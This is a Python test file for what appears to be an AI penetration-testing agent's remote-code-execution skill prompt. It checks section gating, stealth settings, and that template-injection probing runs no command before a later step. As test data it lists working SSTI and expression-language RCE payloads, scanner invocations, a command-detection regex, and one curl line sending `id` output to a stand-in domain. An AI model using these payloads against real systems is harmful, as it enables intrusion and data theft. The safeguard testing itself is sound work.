"""The rce skill beside template_injection.

template_injection owns templates and expression languages. While it is on, rce shows only a
pointer to it; while it is off, a project that runs rce alone keeps the whole class. In that
case nothing on the way to a proof runs a command on the target: a command belongs to Step 5
and later, under the "### Command forms" heading that closes a part.
"""

import itertools
import re
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
sys.path.insert(0, str(Path(__file__).resolve().parent / "tools"))

from orchestrator_helpers.chain_graph_writer import INJECTION_POINT_LEAD_OWNERS  # noqa: E402
from prompts import classification, rce_prompts as rce  # noqa: E402
from record_skill_golden import ALL_TOOLS, RCE_ALONE, SKILLS, render_workflow  # noqa: E402
from state import KNOWN_ATTACK_PATHS  # noqa: E402

HEADINGS = {
    "tools": "## ATTACK SKILL: REMOTE CODE EXECUTION (RCE)",
    "ssti_el": "## TEMPLATES AND EXPRESSION LANGUAGES\n",
    "ssti_el_pointer": "## TEMPLATES AND EXPRESSION LANGUAGES: ANOTHER SKILL",
    "oob_workflow": "## OOB / Blind RCE Workflow",
    "ssti_el_oob": "## Blind Template and Expression Sinks",
    "deserialization_workflow": "## Deserialization Workflow",
    "payload_reference": "## RCE Payload Reference",
    "ssti_el_reference": "## SSTI and Expression Reference",
    "argument_injection": "## ARGUMENT INJECTION (CWE-88)",
    "argument_injection_command": "### Argument injection: one command",
    "soap_client_proxy": "## SOAP CLIENT WITH A CHOSEN ADDRESS",
    "route_exposure_consoles": "## DEBUG CONSOLES AND ENDPOINTS RECON FOUND",
    "heapdump_analysis": "## ANALYSE AN EXPOSED HEAP DUMP",
    "injection_point_leads": "## INJECTION LEADS",
}
SWITCHES = ("RCE_OOB_CALLBACK_ENABLED", "RCE_DESERIALIZATION_ENABLED", "RCE_AGGRESSIVE_PAYLOADS",
            "ROUTE_EXPOSURE_ENABLED", "RCE_HEAPDUMP_ANALYSIS_ENABLED", "INJECTION_POINT_SCAN_ENABLED",
            "STEALTH_MODE")
COMBINATIONS = [dict(zip(SWITCHES, values)) for values in itertools.product((False, True), repeat=len(SWITCHES))]
ROE_OK = {"ROE_ALLOW_DATA_EXFILTRATION": True, "ROE_SENSITIVE_DATA_HANDLING": "limited_collection"}
COMMAND_FORMS = "### Command forms (Step 5 and later, on a confirmed sink only)"


def render(settings=None, alone=True) -> dict:
    """{part id: rendered text}, in the order of the prompt."""
    parts = render_workflow("rce", {**ROE_OK, **(settings or {})}, ALL_TOOLS, False, [],
                            RCE_ALONE if alone else SKILLS)
    out = {}
    for text in parts:
        ids = [part_id for part_id, head in HEADINGS.items() if text.startswith("\n" + head)]
        assert len(ids) == 1, text[:80]
        out[ids[0]] = text
    return out


# -- Which text appears ----------------------------------------------------------

@pytest.mark.parametrize("alone", [True, False], ids=["template_injection off", "template_injection on"])
def test_the_parts_of_every_combination_of_settings(alone):
    for settings in COMBINATIONS:
        oob, consoles = settings["RCE_OOB_CALLBACK_ENABLED"], settings["ROUTE_EXPOSURE_ENABLED"]
        shown = {
            "tools": True, "ssti_el": alone, "ssti_el_pointer": not alone, "oob_workflow": oob,
            "ssti_el_oob": oob and alone,
            "deserialization_workflow": settings["RCE_DESERIALIZATION_ENABLED"],
            "payload_reference": True, "ssti_el_reference": alone,
            "argument_injection": not settings["STEALTH_MODE"],
            "argument_injection_command": not settings["STEALTH_MODE"] and settings["RCE_AGGRESSIVE_PAYLOADS"],
            "soap_client_proxy": not settings["STEALTH_MODE"], "route_exposure_consoles": consoles,
            "heapdump_analysis": consoles and settings["RCE_HEAPDUMP_ANALYSIS_ENABLED"],
            "injection_point_leads": settings["INJECTION_POINT_SCAN_ENABLED"],
        }
        assert list(render(settings, alone)) == [part_id for part_id, on in shown.items() if on], settings


@pytest.mark.parametrize("alone", [True, False])
def test_the_other_parts_are_the_same_text_in_both_cases(alone):
    everything = {name: True for name in SWITCHES}
    here, there = render(everything, alone), render(everything, not alone)
    for part_id in set(here) & set(there):
        assert here[part_id] == there[part_id], part_id


@pytest.mark.parametrize("alone", [True, False])
def test_stealth_takes_only_the_probe_series_out_and_the_scanner_step_says_to_skip_it(alone):
    for aggressive in (False, True):
        loud = render({"STEALTH_MODE": False, "RCE_AGGRESSIVE_PAYLOADS": aggressive}, alone)
        quiet = render({"STEALTH_MODE": True, "RCE_AGGRESSIVE_PAYLOADS": aggressive}, alone)
        out = {"argument_injection", "soap_client_proxy"} | ({"argument_injection_command"} if aggressive else set())
        assert quiet == {p: t for p, t in loud.items() if p not in out} and out <= set(loud)
    if alone:
        assert "Skip both in stealth mode" in render()["ssti_el"]


#: What names the class or one of its engines. The Struts lines are CVE checks, which rce owns.
CLASS_WORDS = re.compile(
    r"SSTI|sstimap|template (?:inj|engine)|template sink|Jinja|Twig|Freemarker|Velocity|\bEJS\b|Thymeleaf|"
    r"Handlebars|Mustache|\bPug\b|\bSpEL\b|MVEL|OGNL|expression.lang|7\*7|\{\{|\{%", re.I)


def test_while_template_injection_is_on_nothing_else_asks_for_that_class():
    for settings in COMBINATIONS:
        parts = render(settings, alone=False)
        for part_id in set(parts) - {"ssti_el_pointer", "injection_point_leads"}:
            for line in parts[part_id].splitlines():
                assert not CLASS_WORDS.search(line) or "Struts" in line, (part_id, line)


def test_the_pointer_names_a_real_skill_and_the_way_there():
    text = " ".join(render(alone=False)["ssti_el_pointer"].split())
    assert re.findall(r'to_skill "(\w+)"', text) == ["template_injection"]
    assert "template_injection" in KNOWN_ATTACK_PATHS
    for phrase in ('action="switch_skill"', "it is not the active skill", "Do not test for it from here",
                   "the rule above against switching does not hold", "name the page and the field in your final answer"):
        assert phrase in text, phrase
    assert "Do NOT switch to other attack methods" in render(alone=False)["tools"]
    assert commands([text]) == []


# -- No reference to a part that is not there --------------------------------------

@pytest.mark.parametrize("alone", [True, False])
def test_every_step_and_section_named_is_in_the_prompt(alone):
    for settings in COMBINATIONS:
        parts = render(settings, alone)
        text = "\n".join(parts.values())
        sub_steps = re.findall(r"^#### (4[A-Z](?:-bis)?)\. ", text, re.M)
        letters = [s[1] for s in sub_steps if not s.endswith("-bis")]
        assert letters == [chr(ord("A") + i) for i in range(len(letters))], sub_steps
        assert set(re.findall(r"\b(4[A-F](?:-bis)?)\b(?! )", text)) <= set(sub_steps)
        assert set(re.findall(r"\b(4[A-F])\b \"", text)) <= set(sub_steps)
        numbered = re.findall(r"^(\d)\. .*(?: -- |shell wrappers|chains)", parts["tools"].split("**TOOLING")[0], re.M)
        numbered += re.findall(r"^(\d)\. ", parts.get("ssti_el", "").split("**Find and confirm")[0], re.M)
        assert numbered == [str(i + 1) for i in range(len(numbered))], numbered
        for part_id in ("ssti_el", "ssti_el_pointer", "ssti_el_oob", "ssti_el_reference"):
            body = parts.get(part_id, "")
            for step in re.findall(r"\bSteps? (\d)", body):
                assert f"### Step {step}:" in parts["tools"], (part_id, step)
            for name in ("SSTI and Expression Reference", "OOB / Blind RCE Workflow"):
                assert name not in " ".join(body.split()) or f"## {name}" in text, (part_id, name)
        assert alone or "SSTI and Expression Reference" not in text


# -- Nothing before the command forms runs a command -------------------------------

COMMAND = re.compile(
    r"popen|os\.system|\bsystem\(|'system'|'exec'|execSync|child_process|getRuntime|forName|ProcessBuilder|"
    r"template\.utility|check_output|subprocess|passthru|shell_exec|proc_open|spawn\(|__subclasses__\(\)\[|\.waitFor|<%=\s*`|\$\(|"
    r"[;|&]\s*(?:id|sleep|cat|whoami|sh|echo)\b|\b(?:curl|wget|ping|dig|nslookup|sleep)\s+[-\d'\"h]", re.I)
#: The scanner lines measured on a target that counts every process it starts: none started one.
SCANNERS = {
    "kali_shell({\"command\": \"sstimap --no-color -u 'http://TARGET/path?param=*' -e eval_generic -r REB "
    "--delay 1\"})",
    "kali_shell({\"command\": \"sstimap --no-color -u 'http://TARGET/submit' -m POST -d 'name=*' -e eval_generic "
    "-r REB --delay 1\"})",
    "execute_nuclei({\"args\": \"-u 'http://TARGET/path?param=abc' -t /root/nuclei-templates/dast/vulnerabilities/"
    "ssti/reflection-ssti.yaml -dast -ni -rl 1\"})",
}


def commands(texts) -> list:
    """Every line, before the command forms, that would run a command on the target."""
    found = []
    for text in texts:
        for line in text.partition(COMMAND_FORMS)[0].splitlines():
            call = re.search(r"\bsstimap\b.* -\w|execute_nuclei\(\{|\bnuclei -|sqlmap", line)
            scans = call and line.strip() not in SCANNERS and not line.startswith("- Never run `sqlmap --ssti`")
            if scans or COMMAND.search(line):
                found.append(line)
    return found


def test_finding_and_confirming_the_class_runs_no_command():
    parts = render()
    texts = [parts[p] for p in ("ssti_el", "ssti_el_oob", "ssti_el_reference")]
    assert commands(texts) == []
    shown = {line for text in texts for line in text.splitlines()}
    assert SCANNERS <= shown
    text = " ".join(parts["ssti_el"].split())
    for rule in ("Find and confirm this class WITHOUT a command on the target",
                 "payloads of Step 3 each run a command: do not use them for this class",
                 "Never run `sqlmap --ssti`, sstimap without `-e eval_generic`, or nuclei's SSTI templates as a set",
                 "twice with different numbers: the sink is CONFIRMED",
                 "Commands begin at Step 5, on a confirmed sink",
                 "The method flag is `-m`; `-X` evaluates code",
                 "never use them to find or confirm"):
        assert rule in text, rule
    assert text.index("**By hand first**") < text.index("**Then a scanner as a second opinion**")


@pytest.mark.parametrize("line", [
    # The detection lines this skill had.
    "kali_shell({\"command\": \"sstimap -u 'http://TARGET/path?param=*' --crawl 0\"})",
    "kali_shell({\"command\": \"sstimap -u 'http://TARGET/submit' --data 'name=*' -X POST\"})",
    "?expr=__import__('os').popen('id').read()          -> Python eval/exec",
    "?expr=Runtime.getRuntime().exec('id')              -> Java OGNL/SpEL",
    "?lang=javascript&code=process.mainModule.require('child_process').execSync('id')",
    "{{config.update(__import__('os').popen('curl http://REGISTERED_DOMAIN/$(id|base64 -w0)').read())}}   (Jinja2)",
    # Near misses of the forms that are allowed.
    "kali_shell({\"command\": \"sstimap --no-color -u 'http://TARGET/path?param=*' -e jinja2 -r REB --delay 1\"})",
    "kali_shell({\"command\": \"sstimap --no-color -u 'http://TARGET/path?param=*' -e eval_generic -r REBT\"})",
    "kali_shell({\"command\": \"sstimap --no-color -u 'http://TARGET/path?param=*' -e eval_generic -r REB "
    "--delay 1 --os-cmd id\"})",
    "execute_nuclei({\"args\": \"-u http://TARGET -tags ssti -dast\"})",
    "kali_shell({\"command\": \"sqlmap -u 'http://TARGET/path?param=1' --ssti\"})",
    "{{['id']|map('passthru')|join}}", "?expr=shell_exec(base64_decode('aWQ='))",
    "{{['id']|filter('system')}}", "<%= `id` %>", "http://TARGET/path?param=test;sleep 1",
    "<#assign x=\"freemarker.template.utility.Execute\"?new()>${x(\"id\")}",
])
def test_the_check_sees_a_harmful_edit(line):
    for part_id in ("ssti_el", "ssti_el_oob", "ssti_el_reference"):
        body, _, forms = render()[part_id].partition(COMMAND_FORMS)
        assert commands([body + line + "\n" + COMMAND_FORMS + forms]) == [line], part_id


def test_the_command_forms_close_their_part_and_keep_every_engine():
    parts = render()
    assert COMMAND_FORMS not in parts["ssti_el"]
    for part_id in ("ssti_el_oob", "ssti_el_reference"):
        assert parts[part_id].count(COMMAND_FORMS) == 1
        assert "\n#" not in re.sub(r"^#(?:set|\{).*$", "", parts[part_id].partition(COMMAND_FORMS)[2], flags=re.M)
    forms = parts["ssti_el_reference"].partition(COMMAND_FORMS)[2]
    for engine in ("Jinja2", "Twig", "Freemarker", "EJS", "Pug", "ERB", "Thymeleaf", "OGNL", "SpEL", "MVEL",
                   "JS eval", "Python eval / exec", "Velocity:", "Handlebars:"):
        assert f"\n{engine}" in forms, engine
    for payload in ("{{lipsum.__globals__.os.popen('id').read()}}", "{{['id']|map('system')|join(',')}}",
                    '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
                    "*{T(java.lang.Runtime).getRuntime().exec('id')}", "new ProcessBuilder({'sh','-c','id'}).start()",
                    "#{ root.process.mainModule.require('child_process').execSync('id') }", "$ex.waitFor()",
                    "{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}", "<%= IO.popen('id').read %>",
                    "().__class__.__bases__[0].__subclasses__()[<idx>](['id'])"):
        assert payload in forms, payload


def test_a_project_that_runs_rce_alone_keeps_the_text_of_the_class():
    text = " ".join("\n".join(render().values()).split())
    for kept in ("Server-side template injection (SSTI) -- Jinja2, Twig, Freemarker, Velocity, EJS, Thymeleaf",
                 "Dynamic eval / expression languages -- OGNL, SpEL, MVEL, EL, JS eval, Python exec",
                 "**SSTI candidates:** params reflected in HTML", "Ruby / Rails -> ERB SSTI",
                 "BEFORE YOU GIVE UP, WRITE A \"FINAL SUMMARY\"", "Test that hypothesis DELIMITER-FREE",
                 "MANDATORY positive canary before you ever write off a sandboxed sink",
                 "Oracle discipline -- SSTI confirmation is MONOTONIC", "Sink commitment -- do NOT diffuse across sinks",
                 "Seed-then-render:", "STORED-RENDER MATRIX", "Map the constraint first (measure, never guess)",
                 "build reserved names without a literal `_`", "PUBLIC-ATTRIBUTE GADGET WALK",
                 "AUTOMATE THIS WALK AS ONE SCRIPT", "**Data-disclosure primitives**",
                 "For SSTI on an arithmetic-evaluating engine", "#### 4F. Eval / expression-language"):
        assert text.count(kept) == 1, kept


# -- The gates are where they were ---------------------------------------------------

def test_blind_lookups_follow_the_oob_setting():
    off = "\n".join(render({"RCE_OOB_CALLBACK_ENABLED": False}).values())
    assert "gethostbyname" not in off and "interactsh-client" not in off
    on = render({"RCE_OOB_CALLBACK_ENABLED": True})["ssti_el_oob"]
    assert "none of its Step 3 payloads: those run a command" in " ".join(on.split())


def test_commands_wait_for_step_5_which_waits_for_the_phase():
    parts = render()
    tools = " ".join(parts["tools"].split())
    assert "request `transition_phase` to exploitation before proceeding" in tools
    assert tools.index("transition_phase") < tools.index("### Step 5: Fingerprint the execution context")
    assert "Stop here unless `RCE_AGGRESSIVE_PAYLOADS`=True" in tools
    assert "under this project's settings and phase rules" in " ".join(parts["ssti_el"].split())


# -- Recon's template leads -----------------------------------------------------------

def test_a_template_lead_is_proven_with_arithmetic_and_no_command_when_rce_runs_alone():
    assert "rce" in INJECTION_POINT_LEAD_OWNERS["template_injection"]
    for settings in COMBINATIONS:
        if not settings["INJECTION_POINT_SCAN_ENABLED"]:
            continue
        parts = render(settings)
        leads = parts["injection_point_leads"]
        assert "'template_injection'" in re.search(r"v\.injection_class IN \[(.*?)\]", leads).group(1)
        assert "yours only while the `template_injection` skill is off" in leads
        row = next(line for line in leads.splitlines() if line.startswith("| `template_injection` |"))
        for phrase in ("NEW arithmetic, twice", "{{7919*6841}}", "find the product in the answer, not the expression",
                       "Code execution is NOT needed"):
            assert phrase in row, phrase
        # The lead's steps without the proofs of the other classes, and the class's own steps.
        way = [line for line in leads.splitlines()
               if not line.startswith(("| `query_injection`", "| `ldap_injection`"))]
        assert commands(["\n".join(way)] + [parts[p] for p in parts if p.startswith("ssti_el")]) == []
        # Naming the engine, which the lead asks for next, has its probes.
        assert "{{7*'7'}}" in parts["ssti_el_reference"].partition(COMMAND_FORMS)[0]
        # The shell lead's own proof does run one: the check reads this part.
        assert commands([leads]) != []


def test_a_lead_is_recorded_at_level_1_and_ends_there():
    parts = {p: " ".join(t.split()) for p, t in render().items()}
    for part_id, rule in (
            ("tools", "a recon lead is recorded as soon as it has the proof its own section asks for, at Level 1"),
            ("ssti_el", "so are recon's `template_injection` leads: stay in this skill for them"),
            ("ssti_el", "ends with its proof: P twice, the name of the engine, one record with its id. No command "
                        "and no extraction for it. Do every lead first."),
            ("ssti_el", "Once a sink has given its proof -- P twice with different numbers"),
            ("ssti_el", "record it, in one entry")):
        assert rule in parts[part_id], rule


def test_the_class_has_an_owner_where_template_injection_cannot_render():
    tools = tuple(t for t in ALL_TOOLS if t != "execute_curl")
    assert render_workflow("template_injection", {}, tools, False, [], SKILLS) == []
    text = "\n".join(render_workflow("rce", {}, tools, False, [], SKILLS))
    assert HEADINGS["ssti_el_pointer"] not in text
    for part_id in ("ssti_el", "ssti_el_oob", "ssti_el_reference"):
        assert HEADINGS[part_id] in text, part_id


#: One line per rule that keeps a proof honest or the target safe.
RULES = {
    "tools": ("**After Step 1, request `transition_phase` to exploitation before proceeding.**",),
    "ssti_el": (
        "The delay, callback and `id` payloads of Step 3 each run a command: do not use them for this class",
        "random.sample(range(1001, 9999), 2)",
        "`7*7` is only for telling engines apart: 49 stands on too many pages to prove it",
        "look for it with separators too", "Skip both in stealth mode", "at most 3 requests per field, no lookup",
        "`-X` evaluates code on the target", "A hit names no engine: repeat it manually via execute_curl with new numbers",
        "No hit does not clear a field", "MUST NOT retract, downgrade",
        "there the fact is the proof, not the product", "(`1/(A*B==P)` and `1/(A*B==P+1)` in Python), twice each",
        "Put ONE of them at a time into the command form",
        "may still have run: do not resend it", "did the product come back, twice with different numbers"),
    "ssti_el_oob": (
        "Not in stealth mode. For a sink of the class above that shows no text, no error and no difference",
        "whose label holds P written out", "`erb10587703.REGISTERED_DOMAIN`, twice with different numbers",
        "A label that still shows the multiplication proves nothing", "Compare a pair instead, twice each",
        "`${1/((A*B==P)?then(1,0))}` answers and the same with P+1 fails",
        '`#if(A*B==P+1)#include("zqx")#end` answers and the same with P fails', "No lookup is INCONCLUSIVE"),
    "ssti_el_reference": (
        "they belong to Step 5 and later, on a sink you already confirmed", "One command at a time"),
}
POINTER_RULES = (
    "(Python, PHP, Ruby) stays here. Confirm it without a command: send",
    "find the result in the answer, repeat with two new numbers", "there a language fact is the proof",
    "Python, one command at a time", "__import__('os').popen('id').read()")


def test_the_rules_of_the_class_are_all_there():
    parts = {p: " ".join(t.split()) for p, t in render().items()}
    for part_id, rules in RULES.items():
        for rule in rules:
            assert parts[part_id].count(rule) == 1, (part_id, rule)
    pointer = " ".join(render(alone=False)["ssti_el_pointer"].split())
    for rule in POINTER_RULES:
        assert pointer.count(rule) == 1, rule


# -- Size and routing --------------------------------------------------------------------

def test_the_text_that_is_always_there_stays_lean_beside_template_injection():
    parts = render({"RCE_OOB_CALLBACK_ENABLED": False, "RCE_DESERIALIZATION_ENABLED": False}, alone=False)
    assert list(parts) == ["tools", "ssti_el_pointer", "payload_reference", "argument_injection", "soap_client_proxy"]
    assert sum(len(parts[p]) for p in ("tools", "ssti_el_pointer", "payload_reference")) <= 21_500
    assert len(parts["argument_injection"]) + len(parts["soap_client_proxy"]) <= 6_000
    assert len(rce.RCE_SSTI_EL_POINTER) <= 1_500


def test_a_named_serializer_leaves_rce_only_while_deserialization_is_offered():
    questions = classification._CLASSIFICATION_INSTRUCTIONS["rce"]
    assert "classify **deserialization** instead when that skill is listed, else **rce**" in questions
    assert questions.count("(classify **template_injection** instead when that skill is listed)") == 2
    section = " ".join(classification._RCE_SECTION.split())
    assert "a gadget tool when that skill is listed, else here" in section
    assert "go there when that skill is listed, else here" in section


@pytest.mark.parametrize("name", ["RCE_SSTI_EL", "RCE_SSTI_EL_POINTER", "RCE_SSTI_EL_OOB", "RCE_SSTI_EL_REFERENCE"])
def test_the_new_parts_are_plain_text(name):
    import prompts
    text = getattr(rce, name)
    assert name in prompts.__all__ and getattr(prompts, name) is text
    assert "\u2014" not in text
    assert not re.search(r"\{rce_\w+\}|kali_shell\(\{\{|execute_nuclei\(\{\{", text)
